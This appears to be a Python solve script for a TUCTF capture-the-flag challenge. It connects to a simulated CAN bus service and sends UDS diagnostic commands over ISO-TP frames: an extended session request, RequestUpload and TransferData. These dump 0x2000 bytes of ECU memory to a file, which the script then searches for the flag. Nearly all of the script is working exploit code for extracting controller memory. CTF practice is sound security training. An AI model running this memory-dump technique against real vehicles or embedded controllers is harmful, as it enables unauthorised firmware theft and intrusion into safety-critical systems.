#!/usr/bin/env python3
import socket, time, re
HOST, PORT = "chal.tuctf.com", 30006
PHYS=0x7E3; RID=f"{PHYS+8:03X}"
def connect():
    for i in range(6):
        try:
            s=socket.socket(); s.settimeout(15); s.connect((HOST,PORT)); return s
        except Exception as e:
            print(f"[retry {i+1}] {e}"); time.sleep(2)
    raise SystemExit("no connect")
sock=connect()
def drain(idle=0.6, cap=4.0):
    sock.settimeout(idle); buf=b""; t0=time.time()
    while time.time()-t0<cap:
        try:
            ch=sock.recv(65536)
            if not ch: break
            buf+=ch
        except socket.timeout: break
    return buf.decode(errors="replace")
def cmd(c, idle=0.6):
    sock.sendall((c+"\n").encode()); return drain(idle)
def frames(out, rid):
    r=[]
    for m in re.finditer(r"\)\s+([0-9A-Fa-f]{3})\s+\[(\d+)\]\s+((?:[0-9A-Fa-f]{2}\s*)+)", out):
        if m.group(1).upper()==rid.upper():
            r.append([int(x,16) for x in m.group(3).split()][:int(m.group(2))])
    return r
def reasm(out, rid):
    fl=frames(out,rid); i=0
    while i<len(fl):
        f=fl[i]
        if f and (f[0]>>4)==1:
            tot=((f[0]&0xF)<<8)|f[1]; buf=bytearray(bytes(f[2:])); j=i+1
            while len(buf)<tot and j<len(fl):
                g=fl[j]
                if g and (g[0]>>4)==2: buf+=bytes(g[1:])
                j+=1
            return bytes(buf[:tot])
        if f and (f[0]>>4)==0 and len(f)>1: return bytes(f[1:1+(f[0]&0xF)])
        i+=1
    return b""
def iso_req(payload):
    out=""
    if len(payload)<=7:
        out+=cmd(f"send {PHYS:03X}#{(bytes([len(payload)])+payload).ljust(8,chr(0).encode()).hex().upper()}")
    else:
        tot=len(payload)
        ff=(bytes([0x10|((tot>>8)&0xF),tot&0xFF])+payload[:6]).ljust(8,b'\0')
        out+=cmd(f"send {PHYS:03X}#{ff.hex().upper()}")
        rest=payload[6:]; sn=1
        for i in range(0,len(rest),7):
            cf=(bytes([0x20|(sn&0xF)])+rest[i:i+7]).ljust(8,b'\0')
            out+=cmd(f"send {PHYS:03X}#{cf.hex().upper()}"); sn=(sn+1)&0xF
    return out

print(drain()); cmd("listen diag"); cmd(f"send {PHYS:03X}#0210030000000000")

TOTAL=0x2000
pl=bytes([0x35,0x00,0x44])+(0x00010000).to_bytes(4,'big')+TOTAL.to_bytes(4,'big')
rq=iso_req(pl)
acc=None
for by in frames(rq,RID):
    if len(by)>=2 and by[1]==0x75: acc=("OK",by)
    if len(by)>=4 and by[1]==0x7F: acc=("NEG",by)
print("RequestUpload acc:",acc)

mem=bytearray(); bsc=1
for blk in range(40):
    out=cmd(f"send {PHYS:03X}#02360{bsc & 0xF:01X}{(bsc>>4)&0xF:01X}000000000000" if False else f"send {PHYS:03X}#0236{bsc:02X}0000000000")
    out+=cmd(f"send {PHYS:03X}#3000000000000000")
    out+=cmd("wait 300")
    data=reasm(out,RID)
    if not data or data[0]!=0x76: 
        print(f"block {bsc}: stop ({data[:4].hex() if data else 'none'})"); break
    piece=data[2:]
    mem+=piece
    if len(piece)==0 or len(mem)>=TOTAL: break
    bsc=(bsc+1)&0xFF
cmd(f"send {PHYS:03X}#0137000000000000")
sock.close()

print("total read:",len(mem))
open("appimg.bin","wb").write(mem)
# scan printable runs >=6 and TUCTF
import re as _re
for m in _re.finditer(rb"[ -~]{6,}", bytes(mem)):
    print(f"@{m.start():04X}: {m.group().decode()}")
fl=_re.search(rb"TUCTF\{[^}]*\}", bytes(mem))
print("\nFLAG:", fl.group().decode() if fl else "not found in this range")
print("hex head:", bytes(mem[:32]).hex())